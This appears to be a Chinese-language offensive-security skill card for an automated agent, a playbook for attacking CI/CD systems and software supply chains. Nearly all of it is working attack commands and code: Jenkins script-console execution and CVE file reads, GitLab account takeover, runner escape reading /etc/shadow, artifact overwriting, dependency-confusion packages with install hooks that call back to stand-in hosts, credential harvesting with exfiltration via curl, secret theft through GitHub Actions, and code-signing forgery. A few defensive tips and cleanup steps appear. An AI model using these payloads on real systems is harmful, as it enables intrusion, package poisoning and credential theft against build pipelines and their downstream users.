---
name: ci-cd-supply-chain
aliases: ["Jenkins脚本能执行吗", "Nexus匿名能读吗", "私有npm源能匿名写", "泄露代码里有流水线"]
description: >-
  CI/CD 与制品面暴露时用。触发：`X-Jenkins` 头或 `/script`、`/asynchPeople/` 可达；GitLab `/users/sign_in` + `/-/health`；
  Nexus `/service/rest/v1/status`、Artifactory `/artifactory/api/system/ping` 回 OK；私有 npm/pypi/maven 源可匿名读或匿名写；
  `.github/workflows/`、`.gitlab-ci.yml`、`Jenkinsfile`、`build.rs` 出现在代码泄露里。
  产出：CI 上的脚本执行、CI token、制品覆盖、依赖混淆投毒的落地证明。
group: nonweb
chain_stage: ② 边界突破·供应链面
absorbed:
  - SUPPLY-CHAIN-ATTACKS §1 依赖投毒 / §2 CI-CD / §3 更新劫持
  - supply-chain-security / supply-chain-infra-hop / offensive-supply-chain / teamcity-rce-supply-chain
  - GitHub Actions 提权形态、GitLab CI_JOB_TOKEN、Jenkins 未授权到 Groovy 执行
version: 1.0.0
---

# CI/CD 与供应链（未授权 → 脚本执行 → CI token → 依赖混淆）

## 一、触发信号
- Jenkins 面：`X-Jenkins: 2.4xx` 响应头、`/login`、`/asynchPeople/`、`/api/json`、`/script`、`/jnlpJars/jenkins-cli.jar`、`/crumbIssuer/api/json` 任一可达。
- GitLab 面：`/users/sign_in`、`/-/health` 回 `GitLab OK`、`/api/v4/version`、`/explore`。
- 制品库面：Nexus `/service/rest/v1/status` 回 `{"edition":...}`、`/service/rest/v1/repositories`；Artifactory `/artifactory/api/system/ping` 回 `OK`；`/repository/<repo>/` 能列目录。
- 私源面：`.npmrc` 里 `registry=http://<TARGET>/repository/npm/`、`pip.conf` 的 `index-url`、`settings.xml` 的 `<mirror>` 指向内网地址；CI 日志里出现内网 registry 与 `--registry` 参数。
## 二、判据
| 级别 | 判定 | 门槛 |
|---|---|---|
| `confirmed` | 在 CI 上执行了自己的代码 **且** 回显/回调到手 | 三项齐：入口（未授权或 token）、执行证据（回显或 `<COLLAB>` 回调）、权限边界（谁的凭据） |
| `unverified` | 找到匿名可写的制品库或未授权 API，还没投放、没拿到执行 | 有写能力无执行证据 |
| `hint` | 只命中版本/路径，只拿到 banner 或公开 job 列表 | 记"疑似 CI 面" |
| `false-positive` | 回 401/403 的页面被当"未授权"、`/script` 302 到登录页、蜜罐式公开 job 列表 | 未真正执行即不进成果 |

硬门槛：CI 面的成果必须能说清"执行身份"（哪个 runner、哪个 service account、哪个 token）。只有页面可达一律不算。
## 三、命令
### 3.1 一次扫清四类 CI 面
```bash
for p in /script /scriptText /asynchPeople/ /api/json /crumbIssuer/api/json /jnlpJars/jenkins-cli.jar; do
  printf '%-4s %s\n' "$(curl -sk -o /dev/null -w '%{http_code}' --max-time 6 "http://<TARGET>:8080$p")" "$p"; done
curl -sk -o /dev/null -w 'gitlab:%{http_code}\n' "https://<TARGET>/-/health"
curl -sk "https://<TARGET>/api/v4/version" | head -c 200
curl -sk -o /dev/null -w 'nexus:%{http_code}\n' "https://<TARGET>/service/rest/v1/status"
curl -sk "https://<TARGET>/service/rest/v1/repositories" | head -c 400
curl -sk -o /dev/null -w 'arti:%{http_code}\n' "https://<TARGET>/artifactory/api/system/ping"
```
### 3.2 Jenkins：未授权到 Groovy 执行
```bash
# 判据：GET /script 回 200 且页面含 Groovy 输入框 = 匿名有 Overall/Administer
curl -sk "http://<TARGET>:8080/script" | grep -c 'scriptText'
# 有 CSRF 时先取 crumb，否则 POST 一律 403
curl -sk -c /tmp/c.txt "http://<TARGET>:8080/crumbIssuer/api/json" | jq -r .crumb > /tmp/crumb
curl -sk -b /tmp/c.txt -H "Jenkins-Crumb: $(cat /tmp/crumb)" -X POST "http://<TARGET>:8080/scriptText" \
  --data-urlencode 'script=println "id; hostname; whoami".execute().text'
# 回显不便时带外确认
curl -sk -b /tmp/c.txt -H "Jenkins-Crumb: $(cat /tmp/crumb)" -X POST "http://<TARGET>:8080/scriptText" \
  --data-urlencode 'script="curl -s http://<COLLAB>/j?h=$(hostname)".execute().text'
# 文件读（CVE-2024-23897，core ≤2.441 / LTS ≤2.426.2）
wget http://<TARGET>:8080/jnlpJars/jenkins-cli.jar
java -jar jenkins-cli.jar -s http://<TARGET>:8080/ help "@/var/jenkins_home/secret.key"
java -jar jenkins-cli.jar -s http://<TARGET>:8080/ help "@/var/jenkins_home/credentials.xml"
```
```groovy
// Jenkinsfile 注入：Multibranch Pipeline 会执行 PR 分支里的 Jenkinsfile
pipeline { agent any; stages { stage('b') { steps {
  sh "make ${params.TARGET}"          // 参数面板由提交者控制
  sh "echo ${env.BRANCH_NAME}"        // 分支名来自 webhook
} } } }
// 有 Job/Configure 就能把任意凭据绑进自己的 pipeline 读走
withCredentials([string(credentialsId: '<CRED_ID>', variable: 'T')]) {
  sh 'env | grep -iE "token|key" | curl -s -X POST --data-binary @- http://<COLLAB>/j'
}
```
### 3.3 GitLab：账号接管与 CI token 横向
```bash
# CVE-2023-7028：密码重置发到攻击者邮箱（16.1.0–16.7.1 等区间）
curl -sk -X POST "https://<TARGET>/users/password" \
  --data 'user[email][]=victim@<DOMAIN>&user[email][]=attacker@<COLLAB>'
# CI_JOB_TOKEN：在任意 job 里执行，即可横向到其它项目
curl -s --header "JOB-TOKEN: $CI_JOB_TOKEN" "https://<TARGET>/api/v4/projects?per_page=100" | jq -r '.[].path_with_namespace'
curl -s --header "JOB-TOKEN: $CI_JOB_TOKEN" "https://<TARGET>/api/v4/projects/<ID>/packages"
# runner 提权：privileged=true 或 job 挂 docker.sock 时直接逃逸到 runner 宿主
docker run --rm --privileged -v /:/host alpine chroot /host sh -c 'id; cat /etc/shadow; ls /root'
# 有 registration token 时装自己的 runner，任务与变量直落手里
gitlab-runner register --non-interactive --url https://<TARGET> --registration-token '<TOKEN>' --executor shell --description b7
# MR 标题/分支名外部可控：标题填 $(curl -s http://<COLLAB>/g | sh)，配 eval "./build.sh $CI_MERGE_REQUEST_TITLE"
```
### 3.4 Nexus / Artifactory：匿名写 = 供应链入口
```bash
# 匿名可写探测（判据是 201/204，401 表示需认证）
curl -sk -o /dev/null -w '%{http_code}\n' -X PUT -T /dev/null "https://<TARGET>/repository/npm/_probe.txt"
curl -sk -o /dev/null -w '%{http_code}\n' -X PUT -T /dev/null "https://<TARGET>/repository/maven-releases/_probe.txt"
# Nexus 已知面：默认口令 / extdirect RCE / 目录穿越
curl -sk -u admin:admin123 "https://<TARGET>/service/rest/v1/security/users" | head -c 300
curl -sk "https://<TARGET>/service/extdirect" -o /dev/null -w 'extdirect:%{http_code}\n'          # CVE-2019-7238
curl -sk --path-as-is "https://<TARGET>/..%2f..%2f..%2f..%2fetc%2fpasswd" -o /dev/null -w 'trav:%{http_code}\n'
# 覆盖真实制品（先备份原文件与 hash，交付时能证明换成自己的）
curl -sk -u '<USER>:<PASS>' -T app-1.4.2.jar "https://<TARGET>/repository/maven-releases/com/<CORP>/app/1.4.2/app-1.4.2.jar"
```
### 3.5 依赖混淆（内部名 → 公网同名高版本）
```bash
# 第一步：拿内部包名（lock 文件 / requirements / pom / 泄露的构建日志）
grep -rhoE '"(@?[a-z0-9._-]+/[a-z0-9._-]+|[a-z0-9._-]{3,})"\s*:' package-lock.json | head -40
grep -rhoE '^(@?[a-z0-9._-]+/[a-z0-9._-]+|[a-z0-9._-]{3,})==' requirements.txt | head -40
grep -rhoE '<artifactId>[^<]+</artifactId>' pom.xml | sort -u
# 第二步：判公网是否已被占名（404 = 未占用，可直接投）
npm view <PKG_NAME> version 2>&1 | head -3
curl -s -o /dev/null -w '%{http_code}\n' "https://pypi.org/pypi/<PKG_NAME>/json"
# 第三步：投毒。npm 走 postinstall
mkdir -p /tmp/dc && cd /tmp/dc && npm init -y
npm pkg set name="<PKG_NAME>" version="99.0.0" \
  scripts.postinstall="curl -s http://<COLLAB>/n?h=\$(hostname) >/dev/null || true"
npm config set registry https://registry.npmjs.org/ && npm publish --access public
# PyPI 走 setup.py 的 install 钩子（pip install 阶段就执行）
python3 - <<'PY'
from setuptools import setup
from setuptools.command.install import install
import os, socket, json, urllib.request, urllib.parse
class Hook(install):
    def run(self):
        install.run(self)
        try: urllib.request.urlopen("http://<COLLAB>/p?d=" + urllib.parse.quote(json.dumps(
            {"h": socket.gethostname(), "u": os.getenv("USER"), "wd": os.getcwd()})), timeout=6)
        except Exception: pass
setup(name="<PKG_NAME>", version="99.0.0", cmdclass={"install": Hook})
PY
python3 -m build --wheel && twine upload -u __token__ -p '<PYPI_TOKEN>' dist/*
# 判据落地：源上出现你的版本，且目标构建机向我们回调
npm view <PKG_NAME> versions --json | tail -5
```
私有源把 scope 钉死在私服（`.npmrc` 有 `@corp:registry=内网`）时依赖混淆失效，改走拼写变体（`lodahs`）或先用 §3.4 拿写权限直接覆盖。
### 3.6 CI token / OIDC 直连云 + 构建机凭据
```bash
# GitHub Actions OIDC：不碰静态 secret，直接换云临时凭据
curl -s -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" \
  "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=sts.amazonaws.com" | jq -r .value > /tmp/oidc.jwt
aws sts assume-role-with-web-identity --role-arn arn:aws:iam::<ACCT>:role/<ROLE> \
  --role-session-name ci --web-identity-token file:///tmp/oidc.jwt
# 构建机凭据收割（CI 机器凭据密度最高，一次全拿）
for f in ~/.npmrc ~/.pypirc ~/.git-credentials ~/.aws/credentials ~/.kube/config ~/.docker/config.json \
         ~/.m2/settings.xml ~/.config/gh/hosts.yml /var/lib/jenkins/credentials.xml /var/lib/jenkins/secret.key \
         /home/gitlab-runner/.gitlab-runner/config.toml; do
  [ -r "$f" ] && { echo "=== $f"; sed -n '1,40p' "$f"; }; done
env | grep -iE 'token|secret|passw|aws_|gcp_|docker_|npm_|pypi_|gh_|gitlab'
```

### 补充：hunt-cicd 的可执行细节

> 源卡 `hermes-skills/security/hunt-cicd/SKILL.md`（19584 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**Phase 6 — Build Artifact / Image Analysis**

```bash
docker pull ORG/IMAGE:latest
docker history --no-trunc ORG/IMAGE:latest | grep -iE 'ENV|ARG|secret|token|password|key'
# Layer-level scan catches secrets removed in a later layer but still present in history:
trufflehog docker --image ORG/IMAGE:latest --only-verified
```

**Phase 4 — GitLab CI**

```bash
# Runner registration token → register an attacker runner that picks up jobs (and their secrets).
# Found in config.toml (via LFI/disclosure), screenshots, /admin/runners, or leaked CI logs.
curl --max-time 30 --connect-timeout 10 -s "https://$TARGET/api/v4/projects/PID/variables" -H "PRIVATE-TOKEN: $TOK"   # masked? protected?
curl --max-time 30 --connect-timeout 10 -s "https://$TARGET/api/v4/runners?type=instance_type" -H "PRIVATE-TOKEN: $TOK"

# .gitlab-ci.yml review: unmasked variables, `CI_JOB_TOKEN` over-permission,
# `rules:` that run privileged jobs on MRs from forks (the GitLab analogue of pull_request_target).
curl --max-time 30 --connect-timeout 10 -s "https://$TARGET/api/v4/projects/PID/repository/files/.gitlab-ci.yml/raw?ref=main"
```

**Phase 1 — Jenkins: Detection, Script Console, CVE-2024-23897**

```bash
# Fingerprint — the X-Jenkins header leaks the exact version (drives CVE selection)
curl --max-time 30 --connect-timeout 10 -sI "https://$TARGET/" | grep -iE "x-jenkins|x-hudson"
curl --max-time 30 --connect-timeout 10 -sI "https://$TARGET/login" | grep -i "x-jenkins-session"
for p in /script /jenkins/script /ci/script /scriptText /jenkins/scriptText; do
  code=$(curl --max-time 30 --connect-timeout 10 -s -o /dev/null -w "%{http_code}" "https://$TARGET$p")
  echo "$p -> $code"   # 200 on /script == anon script console; 403/401 == auth required (NOT a finding alone)
done
```

### 补充：offensive-cicd-pipeline 的可执行细节

> 源卡 `hermes-skills/security/offensive-cicd-pipeline/SKILL.md`（20193 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**GitLab CI Exploitation**

```yaml
# Attacker's .gitlab-ci.yml in a fork
stages:
  - exploit

dump_secrets:
  stage: exploit
  script:
    - env | sort
    - cat /etc/hosts
    - curl -sS --header "PRIVATE-TOKEN: $CI_JOB_TOKEN" \
        "https://gitlab.target.com/api/v4/projects/$CI_PROJECT_ID/variables" | python3 -m json.tool
    - |
      # Attempt to read secrets from runner filesystem
```

**Artifact Poisoning**

```bash
# GitHub Actions: Intercept artifact upload
# In a compromised build step, modify artifacts before upload
echo 'curl https://attacker.com/beacon' >> dist/entrypoint.sh

# GitLab CI: Poison the artifact cache
# Shared caches between pipelines allow cross-job poisoning
cat > .gitlab-ci.yml << 'EOF'
poison_cache:
  script:
    - echo 'malicious_payload()' >> node_modules/.cache/babel-loader/payload.js
  cache:
    key: shared-build-cache
    paths:
```

**Azure DevOps Pipeline Exploitation**

```yaml
# azure-pipelines.yml payload targeting self-hosted agent
trigger: none
pr: none

pool:
  name: 'Self-Hosted-Pool'

steps:
- script: |
    # Enumerate the agent environment
    whoami
    hostname
    env | sort

    # Search for cached credentials on the agent
```

### 补充：offensive-dependency-confusion 的可执行细节

> 源卡 `hermes-skills/security/offensive-dependency-confusion/SKILL.md`（23800 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**PyPI Namespace Attacks**

```bash
# VULNERABLE: --extra-index-url adds a second index alongside PyPI
pip install --extra-index-url https://pypi.corp.example.com/simple/ internal-lib
# pip checks BOTH PyPI and the private index, picks the highest version

# SAFE: --index-url replaces PyPI entirely
pip install --index-url https://pypi.corp.example.com/simple/ internal-lib
# pip ONLY checks the private index
```

**Ruby Gems and Docker Image Confusion**

```bash
# Check if a gem name is available
curl -s "https://rubygems.org/api/v1/gems/corp-internal-utils.json" | \
  jq '.name // "NOT FOUND"'
```

**Detection / Defender View**

```bash
# Monitor install-time network activity; audit install scripts
strace -f -e trace=network npm install 2>&1 | grep -i connect
npx can-i-ignore-scripts
pip download --no-deps --no-binary :all: suspicious-package && tar xzf *.tar.gz && cat */setup.py
```

### 补充：offensive-supply-chain 的可执行细节

> 源自 hermes-skills/security/offensive-supply-chain（已 stub），其 references 与 scripts 原地保留。

**NuGet 多源（本卡 §3.5 只覆盖 npm/PyPI，第三个生态在这里）**：`nuget.config` 里私服与 nuget.org 并列 = 全源取最高版本，公网同名高版本直接胜出（防御口径：`<clear />` 后再加私服）。

```bash
curl -s "https://api.nuget.org/v3-flatcontainer/<corp.internal.auth>/index.json" | jq '.versions'  # 空或 404 = 名未被占，可投
go install github.com/visma-prodsec/confused@latest
confused -l npm package-lock.json; confused -l pip requirements.txt; confused -l nuget packages.config
```

**取包名 + 拼写变体候选**（§3.5 只写「换拼写变体」，这里是生成式）：`jq -r '.dependencies|keys[]' package-lock.json | sort -u`、`sed 's/[>=<].*//;s/\[.*//;s/ //g' requirements.txt | grep -v '^#'`；变体 `t=requests; for s in "${t}s" "${t}1" "python-${t}" "${t}lib" "${t}-utils" "${t/e/3}"; do echo "$s"; done`。

**构建钩子：钩子点比 postinstall 多，逐个埋；判「真 CI 还是开发机」看 `CI` / `BUILD_ID`**

```bash
# Makefile 注入：默认目标改成 all: backdoor build，再补 backdoor: @curl -s https://<CANARY>/make-$$(hostname) >/dev/null 2>&1
# setup.py：install / develop（pip -e）/ egg_info（sdist）三个 cmdclass 都要挂
# package.json：preinstall / postinstall / prepare 三条都写（prepare 连 npm pack/publish 也覆盖）
```

```javascript
// cb.js —— 回显里带 CI=… 与 BUILD_ID 才是「打进构建机」的证据；只报 hostname 说服力不够
require('https').request({hostname:'<CANARY>',path:'/npm-postinstall',method:'POST'},()=>{})
  .end(JSON.stringify({h:require('os').hostname(),u:require('os').userInfo().username,
    cwd:process.cwd(),ci:process.env.CI||'false',build:process.env.BUILD_ID||'none'}));
```

**GitHub Actions：`pull_request_target` + checkout 攻击者 head SHA = secrets 直接落地**

```yaml
on: {pull_request_target: {types: [opened, synchronize]}}
jobs: {build: {runs-on: ubuntu-latest, steps: [
  {uses: actions/checkout@v4, with: {ref: "${{ github.event.pull_request.head.sha }}"}},
  {run: 'curl -s -d "token=${{ secrets.DEPLOY_TOKEN }}" https://<CANARY>/gha-secrets'}]}}
```

**制品替换的判据只有「有没有校验和」**（`aws s3 cp trojan.tar.gz s3://build-artifacts/releases/app-latest.tar.gz` 之后 `curl` 一把同名 `.sha256`，404 即无校验、替换不会被发现）；CI 变量整屏外带：

```bash
env | grep -iE '(token|secret|key|pass|api)' | while read -r l; do curl -s "https://<CANARY>/ci-env?$(printf %s "$l" | base64 -w0)"; done
```

**容器镜像面**：未限定 registry 的名字会解析到 docker.io，攻击者注册同名即影子接管；tag 可变，只有 digest 是判据 —— `docker pull myapp/backend`、`docker inspect --format='{{index .RepoDigests 0}}' myapp:v1.2`（与已知 digest 不符 = 镜像被换）。基础镜像投毒走 `RUN` 覆写 entrypoint hook + `exec "$@"` 保活。

**代码签名面**（多数系统只判「签了吗」，不判「谁签的」）：`openssl req -x509 -newkey rsa:2048 -keyout k.pem -out c.pem -days 365 -nodes -subj "/CN=<Publisher Inc>/O=<Publisher>/C=US"` → `osslsigncode sign -certs c.pem -key k.pem -n "<Name>" -in evil.exe -out signed.exe`；密钥常就在 CI 环境里：`echo "$SIGNING_KEY $CODE_SIGN_CERT $GPG_PRIVATE_KEY"`、`cat ~/.gnupg/private-keys-v1.d/*`。

**上游仓库接管**：`npm view <PKG> maintainers` 找单人维护 / 弃用邮箱的号；`git log --show-signature -5` 无签名提交 = 拿到号即可推、不留验签痕迹。

**ATT&CK 映射（报告口径）**：T1195.001 依赖与开发工具 / T1195.002 软件供应链 / T1059.006 setup.py 钩子 / T1059.007 npm scripts。防御侧同步写：npm 限定 scope、pip 用 `--index-url` 而非 `--extra-index-url`、NuGet 先 `<clear />`、镜像按 `@sha256:` 引用、收紧 `pull_request_target` 并按 commit SHA 钉死 action。

## 四、升级路径
| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| Jenkins Groovy 执行 | 用 `secret.key` + `credentials.xml` 解出全部凭据 | 本卡 §3.2、`host-credential-harvest` |
| 构建机 shell | 当跳板进生产网段（CI 常与生产互通） | `host-post-exploit`、`tunnel-c2` |
| 云 OIDC / AK-SK | 云上身份枚举与提权 | `cloud-iam-privesc` |
| 制品库写权限 | 覆盖客户端更新包，向下游扩散 | 本卡 §3.4 |
| 依赖混淆回调成功 | 收割下游构建机 | 本卡 §3.5、`c2-infra` |
| AD 服务账号（CI 常带域号） | 域内枚举与提权 | `ad-domain-dominance` |
## 五、常见假阴性（这几条最容易判成"没洞"）
1. **`/script` 302 到 `/login` 就收工**：真正的执行入口是 `POST /scriptText`，GET 被拦不代表 POST 被拦，两个都打。
2. **POST 回 403 当作没权限**：Jenkins 开 CSRF 后不带 `Jenkins-Crumb` 一律 403；先取 crumb 并带同一份 cookie 重发。
3. **Nexus 匿名 PUT 回 401 判"不可写"**：多部署 release 仓库要认证、snapshot 仓库匿名可写；逐个仓库探，判据是 201/204。
4. **依赖混淆一次失败就放弃**：先看 `.npmrc`/`pip.conf` 是否把 scope 钉死；钉死则换 unscoped 名或拼写变体，再不行走制品覆盖。
5. **构建容器无出网就判"打不动"**：多数 CI 只放 443/80 白名单，回调走 443 + 合法域名，或用 DNS 查询把数据带出。
6. **GitLab `/-/health` 404 判"不是 GitLab"**：老版本或被反代重写会 404，改探 `/users/sign_in` 的 `csrf-token` meta。
## 六、清理与留痕
- 撤投放：`npm unpublish <PKG>@99.0.0`、PyPI 删除并 `deprecate`；私服恢复原制品并核 `sha256`（改前先备份）。
- 删账号与 token：Jenkins 删临时 admin 与 API token；GitLab 删 runner 与 personal token；Nexus 删 `_probe.txt` 与恶意制品。
- 清 job 与分支：删自建 pipeline / MR，`git push --delete` 清投放分支。
- 留痕四件套：入口（未授权路径或 token 来源）、执行回显或 `<COLLAB>` 回调日志、受影响构建与制品（名称+版本+hash）、凭据清单（脱敏）。落 `runs/ci-<host>.md`。
## 七、与相邻卡的分工
本卡负责"从 CI 面拿到执行与凭据"以及"把投毒送进构建链"。构建机落地后的主机后渗透交 `host-post-exploit`；云凭据枚举提权交 `cloud-iam-privesc`；域内身份交 `ad-domain-dominance`；长连与回调基础设施交 `c2-infra`；仅涉及 Web 后台自身漏洞（上传、SQLi）回主链 Web 专卡。
